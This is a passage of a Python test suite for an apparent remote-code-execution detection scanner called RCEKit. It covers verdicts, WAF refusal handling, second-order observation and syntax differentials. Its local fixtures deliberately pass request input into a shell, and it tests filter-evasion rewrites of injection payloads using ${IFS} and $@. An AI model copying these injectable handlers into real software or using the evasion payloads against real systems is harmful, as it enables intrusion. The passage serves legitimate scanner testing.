        # The stop is triggered by a confirmation and by nothing else; a clean
        # candidate must still get every shape.
        self._run(path="/reflect")
        self.assertEqual(self.gen.settled_probes, 0)
        self.assertEqual(self.gen.settled_carriers, {})

    def test_a_second_order_confirmation_settles_the_carrier_too(self):
        """The stop has to read the verdict the run ends up reporting.

        With `--observe-url` a probe can be negative in the response it drew and
        `executed` on the observed channel a moment later. Deciding the stop
        from the pre-poll verdict left the carrier running after it had in fact
        confirmed, spending the budget the stop exists to hand to carriers not
        yet examined -- the coverage loss this change was written to remove,
        reappearing on the one oracle that needs a second request to answer.
        """
        import http.server
        import socketserver
        import threading
        import urllib.parse as up

        stored = {"value": ""}

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                parsed = up.urlparse(self.path)
                self.send_response(200)
                self.end_headers()
                if parsed.path == "/store":
                    # Swallows the payload: nothing comes back in this response,
                    # so every probe reads negative here.
                    cmd = up.parse_qs(parsed.query).get("cmd", [""])[0]
                    pipe = sh_popen("echo " + cmd + " 2>&1")
                    stored["value"] = pipe.read()
                    pipe.close()
                    out = "stored"
                else:                      # /observe renders what was stored
                    out = stored["value"]
                try:
                    self.wfile.write(out.encode(errors="replace"))
                except BrokenPipeError:
                    pass

        server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Handler)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        try:
            base = f"http://127.0.0.1:{server.server_address[1]}"
            results = self.gen.run_detection(
                [make_record(environment="unix", context="raw")],
                url=f"{base}/store?cmd=FUZZ", methods=["reflected"],
                config={"observe_url": f"{base}/observe"}, timeout=15)
        finally:
            server.shutdown()
            server.server_close()
        import collections
        per_carrier = collections.Counter(
            (r["method"], r["environment"], r["context"]) for r in results
            if r["verdict"] == "executed")
        self.assertTrue(per_carrier, "precondition: the observed channel must confirm")
        self.assertTrue(all("OBSERVED" in r["detail"] for r in results
                            if r["verdict"] == "executed"),
                        "precondition: the confirmation must come from the poll")
        self.assertEqual(set(per_carrier.values()), {1},
                         "a carrier kept probing after it had confirmed on the "
                         f"observed channel: {per_carrier}")
        self.assertGreater(self.gen.settled_probes, 0)

    def test_the_four_tallies_stay_apart(self):
        """Four numbers because they say four different things.

        A profile drop means the probe could not have reached the sink. A
        safety hold means it could and was not sent. A reach note means it went
        further than the tier asked. This one means it could have been sent and
        there was nothing left for it to establish."""
        self._run()
        self.assertGreater(self.gen.settled_probes, 0)
        self.assertEqual(self.gen.profile_dropped_probes, 0)
        self.assertEqual(self.gen.safety_held_probes, 0)


class SecondOrderAdviceTestCase(unittest.TestCase):
    """The one flag that works was the one flag never named.

    Measured against a target that stores on one endpoint and renders through a
    shell on another -- a real RCE. Every probe read `negative`, and the run
    answered with four methods, all of which are also negative there because
    the execution does not happen on the request being measured:

        --methods time   -> negative=4
        --observe-url    -> confirmed, first run

    Worse, that list was gated on `selected <= {reflected, eval}`, so an
    operator who had already tried the expensive methods -- exactly the one
    with nothing left but second order -- was told only that the target might
    be patched.
    """

    def _advice(self, results, observe=None):
        return "\n".join(rcekit.second_order_advice(observe, results))

    def test_it_names_the_flag_and_the_captured_request_form(self):
        joined = self._advice([{"verdict": "negative", "reflected_verbatim": False}])
        self.assertIn("--observe-url", joined)
        self.assertIn("--observe-request", joined)

    def test_it_is_not_gated_on_which_methods_have_run(self):
        """The blind-sink list is; this is not, and that is the point.

        No method rules out "the execution happens elsewhere", so the run that
        has tried everything is the one that most needs to hear it."""
        for results in ([{"verdict": "negative", "reflected_verbatim": False}],
                        [{"verdict": "negative"}],
                        [{"verdict": "negative", "reflected_verbatim": True}]):
            with self.subTest(results=results):
                self.assertTrue(self._advice(results))

    def test_a_named_channel_is_not_suggested_again(self):
        results = [{"verdict": "negative", "reflected_verbatim": False}]
        self.assertEqual(self._advice(results, observe={"url": "http://t/p"}), "")

    def test_the_wording_follows_what_the_run_observed(self):
        echoed = self._advice([{"verdict": "negative", "reflected_verbatim": True}])
        swallowed = self._advice([{"verdict": "negative", "reflected_verbatim": False}])
        self.assertIn("returned your input verbatim", echoed)
        self.assertIn("returned none of it", swallowed)
        self.assertNotEqual(echoed, swallowed)

    def test_an_unmeasured_run_claims_neither(self):
        """An aggregate method decides from a series and records no per-probe
        observation, so a run of `time` alone knows nothing about what came
        back. Saying the input was swallowed on that evidence would be the
        guess this advice exists to avoid."""
        joined = self._advice([{"verdict": "negative"}])
        self.assertNotIn("returned none of it", joined)
        self.assertNotIn("returned your input verbatim", joined)
        self.assertIn("may not be happening on the request being measured", joined)

    def test_one_echoing_probe_is_enough_to_say_so(self):
        joined = self._advice([{"verdict": "negative", "reflected_verbatim": False},
                               {"verdict": "negative", "reflected_verbatim": True}])
        self.assertIn("returned your input verbatim", joined)


class ReflectedVerbatimRecordTestCase(unittest.TestCase):
    """Whether the input came back is observed, not assumed.

    It was already computed on the confirmed path, where it becomes "target
    also reflects the payload verbatim". A negative probe never looked -- and
    the negative run is the one that has to say what it saw.
    """

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")

    def _run(self, route):
        with local_target(route) as base:
            return self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["reflected"],
                max_payloads=4, timeout=15)

    def test_a_target_that_echoes_is_recorded_as_echoing(self):
        # `params` is a flat dict: `[0]` here would echo the first character.
        results = self._run(lambda m, p, params, h, b: (200, params.get("q", "")))
        self.assertTrue(results)
        self.assertTrue(any(r.get("reflected_verbatim") for r in results),
                        "an echoing target was not recorded as echoing")

    def test_a_carrier_payload_counts_as_the_payload(self):
        """Measured against what actually went out, not against `forbidden`.

        A carrier that multiplies through a filter never spells the joined
        `a*b` out -- Liquid sends `{{ a | times: b }}` and Django
        `{% widthratio a 1 b %}` -- so an endpoint echoing the whole payload
        recorded a measured False. A target profile that filters the `*` shapes
        leaves only those, and the run would then report "returned none of it"
        about a target that returned everything."""
        with local_target(lambda m, p, params, h, b: (200, params.get("q", ""))) as base:
            results = self.gen.run_detection(
                [make_record(environment="java", context="raw")],
                url=f"{base}/x?q=FUZZ", methods=["eval"], timeout=15)
        carried = [r for r in results
                   if "times:" in r["payload"] or "widthratio" in r["payload"]]
        self.assertTrue(carried, "precondition: the operand carriers must be sent")
        missed = [r["payload"] for r in carried if not r.get("reflected_verbatim")]
        self.assertFalse(
            missed, f"an echoing target was not recorded as echoing: {missed[:2]}")

    def test_a_delivery_error_records_no_observation_at_all(self):
        """There was no response to look at, so False would be a claim.

        A mixed run where these requests fail while an aggregate method returns
        an ordinary negative would otherwise have the advice say the target
        accepted the input and returned none of it -- about probes that never
        arrived."""
        results = self.gen.run_detection(
            [self.rec], url="http://127.0.0.1:1/x?q=FUZZ", methods=["reflected"],
            max_payloads=2, timeout=3)
        self.assertTrue(results)
        self.assertEqual([r["verdict"] for r in results], ["error"] * len(results))
        self.assertFalse(any("reflected_verbatim" in r for r in results),
                         "a probe that never arrived recorded an observation")
        advice = "\n".join(rcekit.second_order_advice(None, results))
        self.assertIn("may not be happening on the request being measured", advice)
        self.assertNotIn("returned none of it", advice)

    def test_a_target_that_swallows_the_input_is_recorded_as_swallowing(self):
        results = self._run(lambda *a: (200, "<html>saved</html>"))
        self.assertTrue(results)
        self.assertTrue(all(r.get("reflected_verbatim") is False for r in results),
                        "a target that returned nothing was recorded as echoing")


class EvasionRungTestCase(unittest.TestCase):
    """A rung transforms the payload without breaking it.

    The shipped `low` rung substituted `${IFS}` for every space, including the
    ones inside a quoted program: `awk 'BEGIN{print "RK" a+b "RK"}'` became
    `awk${IFS}'BEGIN{print${IFS}"RK"...`, where `${IFS}` is literal text rather
    than an expansion and awk answers with a syntax error. Measured shape by
    shape against an unfiltered target, that cost 8 of the probe shapes the
    canonical form executes and gained none.
    """

    QUOTED = """; awk 'BEGIN{print "RKA" 574354+686963 "RKB"}'"""

    def test_a_quoted_program_keeps_its_spaces(self):
        out = rcekit.evade_spaces(self.QUOTED, "${IFS}")
        self.assertIn("""'BEGIN{print "RKA" 574354+686963 "RKB"}'""", out,
                      f"the substitution went inside the quotes: {out}")
        self.assertNotIn(" awk", out, "the spaces outside the quotes were not replaced")

    def test_a_double_quoted_string_is_left_alone_too(self):
        """`${IFS}` *does* expand inside double quotes, so substituting there
        changes the string the target computes rather than the spacing around
        it."""
        out = rcekit.evade_spaces('echo "a b" c', "${IFS}")
        self.assertIn('"a b"', out)
        self.assertNotIn('" c', out)

    def test_the_command_word_split_stays_outside_an_expansion(self):
        """Applied after the space substitution it lands inside `${IFS}` and
        makes `${I$@FS}`, which is neither an expansion nor a command."""
        out = rcekit.evade_body("; echo RK$((1+2))", "high")
        self.assertNotIn("$@FS", out, out)
        self.assertIn("$@", out, "the command word was not split at all")

    def test_a_word_too_short_to_split_is_left_alone(self):
        self.assertEqual(rcekit.split_command_word("; x 1"), "; x 1")

    def test_each_rung_changes_the_payload(self):
        canonical = "; echo RK$((1+2))"
        low = rcekit.evade_body(canonical, "low")
        high = rcekit.evade_body(canonical, "high")
        self.assertNotIn(" ", low.replace("${IFS}", ""))
        self.assertNotEqual(low, high)
        self.assertEqual(rcekit.evade_body(canonical, "none"), canonical)

    def test_every_rung_is_in_the_ladder(self):
        self.assertEqual(rcekit.EVASION_RUNGS[0], "none",
                         "the ladder must start canonical")
        self.assertIn("low", rcekit.EVASION_RUNGS)
        self.assertIn("high", rcekit.EVASION_RUNGS)


class EscalationTestCase(unittest.TestCase):
    """A rung is paid for where a filter refused, and nowhere else.

    Measured: applying one to every probe broke 8 probe shapes against an
    unfiltered target and improved none, while against a filter that blocks
    whitespace it turned 1 confirmation into 5. So the rung is a retry for a
    refused probe rather than a posture for the run.
    """

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")

    def _run(self, route, evade="high"):
        with local_target(route) as base:
            return self.gen.run_detection(
                [self.rec], url=f"{base}/x?cmd=FUZZ", methods=["reflected"],
                config={"evade": evade}, max_payloads=10, timeout=15)

    @staticmethod
    def _whitespace_filter(method, path, params, headers, body):
        value = params.get("cmd", "")
        if any(c in value for c in (" ", "\t", "\n")):
            return (403, "<html>403 blocked</html>")
        return (200, f"out: {value}")

    @staticmethod
    def _open(method, path, params, headers, body):
        return (200, f"out: {params.get('cmd', '')}")

    def test_an_unfiltered_target_is_never_escalated(self):
        # The counterexample for the whole design: no refusal, no retry, no
        # extra request.
        self._run(self._open)
        self.assertEqual(self.gen.escalated_probes, 0)
        self.assertEqual(self.gen.escalation_wins, {})

    def test_a_refused_probe_is_retried(self):
        self._run(self._whitespace_filter)
        self.assertGreater(self.gen.escalated_probes, 0)

    def test_the_retry_gets_through_a_whitespace_filter(self):
        self._run(self._whitespace_filter)
        self.assertTrue(self.gen.escalation_wins,
                        "no rung converted a refusal, so the ladder bought nothing")

    def test_the_ceiling_is_honoured(self):
        self._run(self._whitespace_filter, evade="low")
        self.assertNotIn("high", self.gen.escalation_wins)

    def test_none_disables_the_retry_entirely(self):
        self._run(self._whitespace_filter, evade="none")
        self.assertEqual(self.gen.escalated_probes, 0)

    def test_the_ladder_a_run_builds_does_not_depend_on_the_rung(self):
        """The rung is a retry, so the probes offered are the same either way.

        This is what the old behaviour cost: `--evade low` built a different,
        smaller ladder and 13 fewer of its probes executed."""
        import random as _random
        built = {}
        for rung in rcekit.EVASION_RUNGS:
            gen = RCEKit()
            method = rcekit.ReflectedMath(gen, {"evade": rung})
            built[rung] = [p.payload for p in method.build_probes(
                self.rec, _random.Random(11))]
        self.assertEqual(built["none"], built["low"])
        self.assertEqual(built["none"], built["high"])


class EscalationBoundaryTestCase(unittest.TestCase):
    """Where a rung may be applied, and where applying it manufactures a lie.

    Every one of these was a way for the retry to turn a vulnerable target into
    a `negative` -- which is worse than the `blocked` it was added to replace,
    because `blocked` at least says the run learned nothing.
    """

    def setUp(self):
        self.gen = RCEKit()

    def _refuse_whitespace(self, method, path, params, headers, body):
        value = params.get("cmd", "")
        if any(c in value for c in (" ", "\t", "\n")):
            return (403, "<html>403 blocked</html>")
        return (200, f"out: {value}")

    def _run(self, record, methods=("reflected",), config=None):
        with local_target(self._refuse_whitespace) as base:
            return self.gen.run_detection(
                [record], url=f"{base}/x?cmd=FUZZ", methods=list(methods),
                config=dict(config or {}, evade="high"), max_payloads=8, timeout=15)

    def test_a_windows_probe_is_never_rewritten_with_posix_syntax(self):
        """`${IFS}` and `$@` mean nothing to cmd.exe.

        The transformed payload loses its spaces, so a whitespace filter
        answers 200 and the retry counts as a win -- while cmd.exe cannot run
        it. The probe then reads `negative` instead of `blocked`, and a
        vulnerable target looks clean."""
        self._run(make_record(environment="windows", context="raw"))
        self.assertEqual(self.gen.escalation_wins, {},
                         "a POSIX rung was counted as getting a Windows probe through")

    def test_a_unix_probe_still_escalates(self):
        # The guard is about dialect, not about switching escalation off.
        self._run(make_record(environment="unix", context="raw"))
        self.assertGreater(self.gen.escalated_probes, 0)

    def test_a_quote_breakout_context_is_transformed(self):
        """The payload opens by *closing* the application\'s quote.

        Reading that leading quote as an opener left the whole body untouched,
        so the rung did nothing on exactly the contexts a filter is most likely
        to sit in front of."""
        for context in ("shell_single_quoted", "shell_double_quoted"):
            with self.subTest(context=context):
                wrapped = rcekit.evade_body(
                    "'; echo RK$((1+2)) #" if "single" in context
                    else '"; echo RK$((1+2)) #',
                    "high", opens_closed=True)
                self.assertIn("${IFS}", wrapped, wrapped)
                self.assertIn("$@", wrapped, wrapped)

    def test_a_quote_that_really_opens_is_still_respected(self):
        # Without the flag the leading quote opens, which is what a quoted
        # program inside a payload does.
        untouched = rcekit.evade_body("awk 'BEGIN{print 1 + 2}'", "low")
        self.assertIn("'BEGIN{print 1 + 2}'", untouched,
                      "the quoted program lost its spaces")


class RedirectIsNeverRetriedTestCase(unittest.TestCase):
    """A shape whose command redirects stays canonical.

    The build-time transform took an explicit `evade=False` for these, and that
    parameter stopped doing anything the moment the rung became a retry -- a
    guard lost in the move rather than removed on purpose. It is enforced where
    the retry now happens.
    """

    def setUp(self):
        self.gen = RCEKit()

    def test_a_file_probe_is_not_retried(self):
        import random as _random
        record = make_record(environment="unix", context="raw")
        method = rcekit.FileBased(self.gen, {"webroot": "/var/www",
                                             "web_base_url": "http://t"})
        probes = method.build_probes(record, _random.Random(1))
        self.assertTrue(probes, "precondition: the method must build probes")
        self.assertTrue(all(">" in p.payload for p in probes),
                        "precondition: these are the redirect shapes")
        self.gen.config_evade = "high"
        self.gen.contexts = {}
        for probe in probes[:2]:
            with self.subTest(payload=probe.payload[:40]):
                delivery = rcekit.SingleRequestDelivery(
                    self.gen, "http://127.0.0.1:1/x", "GET", None, None,
                    "query_value", "raw")
                self.assertIsNone(self.gen._escalate(
                    method, probe, record, delivery, 1.0, 200))
        self.assertEqual(self.gen.escalated_probes, 0)

    def test_the_followup_is_read_again_after_a_retry_that_lands(self):
        """`file` writes its token on the request that arrives.

        A followup fetched before the retry is a read of a file that did not
        exist yet. The redirect guard above means `file` itself is never
        retried, so this pins the rule for any method that carries a followup
        without a redirect."""
        source = (REPO_ROOT / "rcekit.py").read_text(encoding="utf-8")
        marker = "Fetch the followup again."
        self.assertIn(marker, source,
                      "a retry that lands never re-reads the followup channel")
        window = source[source.index(marker):]
        self.assertLess(window.index("probe.followup"), window.index("obs = Observation("),
                        "the followup is re-read after the observation is built")


class PayloadRefusedTestCase(unittest.TestCase):
    """A probe a filter refused is not a probe that found nothing.

    `negative` asserts that the probes reached the target. A 403 from a WAF
    means they reached a filter, and the sink never saw a payload -- the same
    false clean `nothing-tested` exists to prevent, one level further in.

    Measured against a real command injection behind a filter that 403s a space
    or a separator: every probe refused, and the run reported `negative=10`.
    """

    def test_the_signal_is_differential(self):
        # The control got through and the probe did not, so what was refused is
        # the payload.
        self.assertTrue(rcekit.payload_refused(403, 200))
        self.assertTrue(rcekit.payload_refused(406, 200))
        self.assertTrue(rcekit.payload_refused(429, 302))

    def test_an_endpoint_that_refuses_everything_is_not_a_filter(self):
        """An auth wall, or a path that does not exist for this session.

        Without the differential this is the false positive: every probe would
        be reported as blocked on an endpoint that was simply never open."""
        self.assertFalse(rcekit.payload_refused(403, 403))
        self.assertFalse(rcekit.payload_refused(401, 401))

    def test_a_server_error_is_not_a_refusal(self):
        # A 5xx is as likely to be the payload *breaking* the application, which
        # means it reached something. Reading that as blocked would hide the one
        # response saying the sink is live.
        self.assertFalse(rcekit.payload_refused(500, 200))
        self.assertFalse(rcekit.payload_refused(502, 200))

    def test_a_probe_that_never_arrived_is_not_a_refusal(self):
        self.assertFalse(rcekit.payload_refused(None, 200))
        self.assertFalse(rcekit.payload_refused(403, None))

    def test_a_fully_refused_run_is_never_reported_negative(self):
        self.assertEqual(
            rcekit.overall_detection_verdict([{"verdict": "blocked"}] * 3), "blocked")
        self.assertEqual(
            rcekit.overall_detection_verdict(
                [{"verdict": "blocked"}, {"verdict": "error"}]), "blocked")

    def test_a_run_that_got_some_probes_through_is_a_real_negative(self):
        # The sink saw those and did nothing, which is what `negative` means.
        self.assertEqual(
            rcekit.overall_detection_verdict(
                [{"verdict": "blocked"}] * 9 + [{"verdict": "negative"}]), "negative")

    def test_a_confirmation_still_outranks_everything(self):
        self.assertEqual(
            rcekit.overall_detection_verdict(
                [{"verdict": "blocked"}] * 5 + [{"verdict": "executed"}]), "executed")


class FilteredTargetRunTestCase(unittest.TestCase):
    """The whole path, against a target that is vulnerable behind a filter.

    The unit tests above pin the predicate and the wording. This is the one
    that would have caught the original defect: a real run, a real refusal, and
    the verdict the operator actually reads.
    """

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")

    def _filtered(self, blocked_tokens):
        """A route that refuses any payload carrying one of ``blocked_tokens``
        and otherwise echoes, so the control gets through and probes do not."""
        def route(method, path, params, headers, body):
            value = params.get("q", "")
            if any(token in value for token in blocked_tokens):
                return (403, "<html>403 Forbidden: blocked by security policy</html>")
            return (200, f"ok: {value}")
        return route

    def test_a_filtered_run_reports_blocked_not_negative(self):
        with local_target(self._filtered((" ", ";", "`", "|", "&"))) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["reflected"],
                max_payloads=6, timeout=15)
        self.assertTrue(results)
        self.assertEqual(rcekit.overall_detection_verdict(results), "blocked",
                         f"verdicts were {[r['verdict'] for r in results]}")
        self.assertEqual(self.gen.refused_probes, len(results))
        self.assertIn(403, self.gen.refused_statuses)

    def test_the_evidence_says_the_sink_never_saw_it(self):
        with local_target(self._filtered((" ", ";", "`", "|", "&"))) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["reflected"],
                max_payloads=3, timeout=15)
        detail = results[0]["detail"]
        self.assertIn("403", detail)
        self.assertIn("the sink never saw it", detail)

    def test_an_endpoint_that_refuses_everything_stays_negative(self):
        """The control is refused too, so nothing says the payload was the
        problem. Without the differential this whole run would read as blocked
        on a target that was simply never open."""
        with local_target(lambda *a: (403, "<html>403: authentication required</html>")) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["reflected"],
                max_payloads=3, timeout=15)
        self.assertTrue(results)
        self.assertEqual(self.gen.refused_probes, 0)
        self.assertNotIn("blocked", {r["verdict"] for r in results})

    def test_a_target_that_lets_everything_through_records_no_refusal(self):
        with local_target(lambda m, p, params, h, b: (200, f"ok: {params.get('q','')}")) as base:
            self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["reflected"],
                max_payloads=3, timeout=15)
        self.assertEqual(self.gen.refused_probes, 0)
        self.assertEqual(self.gen.refused_statuses, {})

    def test_a_confirmation_through_the_filter_still_confirms(self):
        """A filter that misses one shape must not turn the finding into a
        refusal. The verdict is decided per probe, so the one that got through
        keeps its own."""
        def route(method, path, params, headers, body):
            value = params.get("q", "")
            # Only `;` is filtered, so the pipe, chain, newline and raw shapes
            # all still arrive. A filter that blocks every shape is the case
            # above; this is the one that misses.
            if ";" in value:
                return (403, "<html>403 Forbidden</html>")
            return (200, f"ok: {value}")
        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["reflected"],
                max_payloads=8, timeout=15)
        self.assertIn("blocked", {r["verdict"] for r in results})
        self.assertNotEqual(rcekit.overall_detection_verdict(results), "blocked",
                            "a run with probes that got through is not blocked")


class RefusalNeverUnmakesEvidenceTestCase(unittest.TestCase):
    """A 4xx does not unmake what the run observed.

    An application can execute the payload and then answer 400 with the output
    in the body -- post-execution validation, an error page that echoes what it
    choked on. The oracle has already proven execution from a value random to
    that probe; replacing that with `blocked` turns demonstrated RCE into a
    false negative, which is the one outcome worse than the false clean this
    verdict was added to remove.

    `negative` is the only verdict a refusal replaces, because it is the only
    one a refusal contradicts: it claims the probes reached the target and
    found nothing.
    """

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")

    def test_a_confirmation_delivered_with_a_4xx_survives(self):
        def route(method, path, params, headers, body):
            value = params.get("q", "")
            if not value.startswith("rcekit-control"):
                # Executes, then rejects: the computed value is in the body of a
                # 400 the payload-free control never gets.
                pipe = sh_popen(value + " 2>&1")
                out = pipe.read()
                pipe.close()
                return (400, f"<html>could not process: {out}</html>")
            return (200, "ok")

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["reflected"],
                max_payloads=6, timeout=15)
        verdicts = {r["verdict"] for r in results}
        self.assertIn("executed", verdicts,
                      f"a proven execution was overwritten: {verdicts}")
        self.assertEqual(rcekit.overall_detection_verdict(results), "executed")

    def test_the_refusal_is_still_counted_even_when_it_replaces_nothing(self):
        # The run should still say a filter answered, whatever the verdict was.
        self.test_a_confirmation_delivered_with_a_4xx_survives()
        self.assertGreater(self.gen.refused_probes, 0)

    def test_only_a_negative_is_replaced(self):
        for status in ("executed", "timing-sink", "file-write", "file-read",
                       "evaluation-sink",
                       "needs-review", "lookup-sink", "deserialization-sink",
                       "inconclusive", "error"):
            with self.subTest(status=status):
                self.assertIsNone(
                    self.gen._refusal(403, 200, rcekit.Verdict(status, "evidence")),
                    f"{status} rests on something observed and must not be replaced")
        self.assertIsNotNone(
            self.gen._refusal(403, 200, rcekit.Verdict("negative", "nothing found")))


class CallbackMethodRefusalTestCase(unittest.TestCase):
    """`oob`, `lookup` and `deser` decide per probe from a series.

    That branch returned before refusal was looked at, so a run whose every
    callback probe was refused reported `negative` for each of them -- because
    no callback arrived. The exact false clean this verdict exists to remove,
    on three of the eight methods, and the three that most look like a clean
    target when they are wrong.
    """

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="java", context="raw")

    def test_a_filtered_callback_run_is_blocked_not_negative(self):
        def route(method, path, params, headers, body):
            value = params.get("q", "")
            if not value.startswith("rcekit-control"):
                return (403, "<html>403 Forbidden</html>")
            return (200, "ok")

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["deser"],
                config={"deser_formats": ["java"]}, max_payloads=4, timeout=15)
        self.assertTrue(results, "precondition: the method must build probes")
        self.assertEqual(rcekit.overall_detection_verdict(results), "blocked",
                         f"verdicts were {[r['verdict'] for r in results]}")
        self.assertGreater(self.gen.refused_probes, 0)

    def test_the_requests_are_counted_not_the_rows(self):
        """An aggregate method fires a ladder and reports few rows, so a tally
        drawn from rows and one drawn from requests describe the same run with
        different arithmetic."""
        def route(method, path, params, headers, body):
            value = params.get("q", "")
            if not value.startswith("rcekit-control"):
                return (403, "<html>403</html>")
            return (200, "ok")

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["deser"],
                config={"deser_formats": ["java"]}, max_payloads=4, timeout=15)
        self.assertEqual(self.gen.refused_probes,
                         sum(self.gen.refused_statuses.values()))
        self.assertGreaterEqual(self.gen.delivered_probes, self.gen.refused_probes)
        self.assertGreaterEqual(self.gen.delivered_probes, len(results))


class SyntaxDifferentialTestCase(unittest.TestCase):
    """The valid/invalid differential, and the five ways it can lie.

    Three of the tests below exist to keep it quiet rather than to make it
    speak, and one of those is the reason the method is shaped the way it is: a
    filter that refuses malformed syntax and lets the well-formed form through
    produces a perfect differential with no parser behind it, on exactly the
    hardened targets this tool is aimed at.
    """

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")

    # (opener, closer) per form, for the fixtures below.
    DELIMS = (("${", "}"), ("{{", "}}"), ("#{", "}"), ("%{", "}"),
              ("<%=", "%>"), ("@(", ")"))

    @classmethod
    def _malformed(cls, value):
        """What a parser would choke on: an opening delimiter with no closer
        after it. A brace count was tried first and was too coarse -- it read
        `@(a*b` as well formed and a quoted wrapper's own `#` as a closer, so
        the fixture answered alike where a parser would not."""
        for opener, closer in cls.DELIMS:
            at = value.find(opener)
            if at < 0:
                continue
            if closer not in value[at + len(opener):]:
                return True
        return False

    # The one pair a context wrapper repairs. `$(` ... `)` closes the broken
    # `@(a*b` with its own paren, so in that context the pair is not a pair any
    # more -- and the form is reported as NOT TESTED rather than negative,
    # which is what `_pair_survives` is for. Measured rather than reasoned.
    REPAIRED = ("@()", "shell_subshell")
    UNTESTED = "asks nothing here"

    def _run(self, route, **config):
        with local_target(route) as base:
            return self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["syntax"],
                config=config, timeout=15)

    # -- what it is for ------------------------------------------------------

    def test_a_target_that_parses_the_syntax_is_reported(self):
        def route(method, path, params, headers, body):
            value = params.get("q", "")
            if value.startswith("rcekit-"):
                return 200, "<html><body><p>No results</p></body></html>"
            if self._malformed(value):
                return 500, ("<html><body><h1>Internal Server Error</h1>"
                             "<pre>TemplateSyntaxError</pre></body></html>")
            return 200, "<html><body><p>No results</p></body></html>"

        results = self._run(route)
        self.assertTrue(results, "precondition: the method must build probes")
        self.assertEqual(
            {r["verdict"] for r in results}, {"syntax-sink"},
            f"verdicts were {[(r['payload'], r['verdict']) for r in results]}")
        detail = results[0]["detail"]
        self.assertIn("something on the target parsed this syntax", detail)
        self.assertIn("nothing here says it evaluates what it parses", detail,
                      "the finding has to disclaim the evaluator it does not prove")

    def test_a_wrapper_that_repairs_the_broken_half_reports_it_untested(self):
        """A subshell context closes `@(a*b` with its own paren, so that form's
        two halves would both be well formed there and the pair asks nothing.

        It reported `negative` until 3.18.1, which is a clean bill of health
        for a question nobody put to the target -- the one thing the README's
        opening promises the tool never does. No probe is spent on such a form
        now, and the row says it was not tested."""
        def route(method, path, params, headers, body):
            value = params.get("q", "")
            if value.startswith("rcekit-"):
                return 200, "<html><body><p>No results</p></body></html>"
            if self._malformed(value):
                return 500, "<html><body><h1>Internal Server Error</h1></body></html>"
            return 200, "<html><body><p>No results</p></body></html>"

        results = self._run(route)
        form, context = self.REPAIRED
        subshell = [r for r in results if r["context"] == context]
        self.assertTrue(subshell, "no carrier ran in a subshell context")
        self.assertNotIn(form, {r["detail"].split(":")[0] for r in subshell},
                         "a form whose pair the context voids must not get a verdict, "
                         "and least of all a negative one")
        self.assertEqual(len(subshell), len(self.DELIMS) - 1,
                         "five forms survive that wrapper, so five rows")
        # Not silence: the run discloses what it did not ask.
        self.assertGreater(self.gen.untested_shapes, 0)
        note = " ".join(self.gen.untested_notes)
        self.assertIn(context, note)
        self.assertIn(form, note)
        self.assertIn(self.UNTESTED, note)

    def test_a_target_that_answers_both_forms_alike_is_negative(self):
        def route(method, path, params, headers, body):
            return 200, "<html><body><p>No results</p></body></html>"

        results = self._run(route)
        self.assertEqual({r["verdict"] for r in results}, {"negative"})
        self.assertEqual(rcekit.overall_detection_verdict(results), "negative",
                         "a shape the context could not carry is disclosed, not voted: "
                         "the verdicts describe what was measured")

    # -- the three guards that keep it quiet ---------------------------------

    def test_a_filter_that_refuses_only_the_malformed_half_is_not_a_finding(self):
        """The guard this method is shaped around. A WAF answering 403 to
        malformed syntax and 200 to the well-formed form produces a textbook
        differential, and nothing on the target ever parsed an expression."""
        def route(method, path, params, headers, body):
            value = params.get("q", "")
            if value.startswith("rcekit-"):
                return 200, "<html><body><p>No results</p></body></html>"
            if self._malformed(value):
                return 403, "<html><head><title>403 Forbidden</title></head></html>"
            return 200, "<html><body><p>No results</p></body></html>"

        results = self._run(route)
        self.assertTrue(results)
        self.assertNotIn("syntax-sink", {r["verdict"] for r in results},
                         "a filter was read as a parser")
        inconclusive = [r for r in results if r["verdict"] == "inconclusive"]
        self.assertGreaterEqual(len(inconclusive), len(results) - 1,
                                f"verdicts were {[r['verdict'] for r in results]}")
        self.assertIn("because of the filter and not because anything parsed",
                      inconclusive[0]["detail"])

    def test_a_filter_that_refuses_both_halves_is_blocked(self):
        def route(method, path, params, headers, body):
            value = params.get("q", "")
            if value.startswith("rcekit-"):
                return 200, "<html><body><p>No results</p></body></html>"
            return 403, "<html><head><title>403 Forbidden</title></head></html>"

        results = self._run(route)
        self.assertEqual({r["verdict"] for r in results}, {"blocked"})
        self.assertEqual(rcekit.overall_detection_verdict(results), "blocked")

    def test_a_target_that_echoes_the_probe_is_not_a_finding(self):
        def route(method, path, params, headers, body):
            value = params.get("q", "")
            return 200, f"<html><body><p>No results for {value}</p></body></html>"

        results = self._run(route)
        self.assertNotIn("syntax-sink", {r["verdict"] for r in results})
        self.assertIn("the response carries the probe back", results[0]["detail"])

    def test_an_endpoint_that_will_not_hold_still_is_not_a_finding(self):
        """The same malformed probe is sent twice inside one batch, so a page
        that changes structure between adjacent requests cannot answer. The
        banner alternates, which makes the two adjacent sendings of the broken
        form differ whatever the batch's parity."""
        state = {"n": 0}

        def route(method, path, params, headers, body):
            state["n"] += 1
            banner = "<div>notice</div>" if state["n"] % 2 == 0 else ""
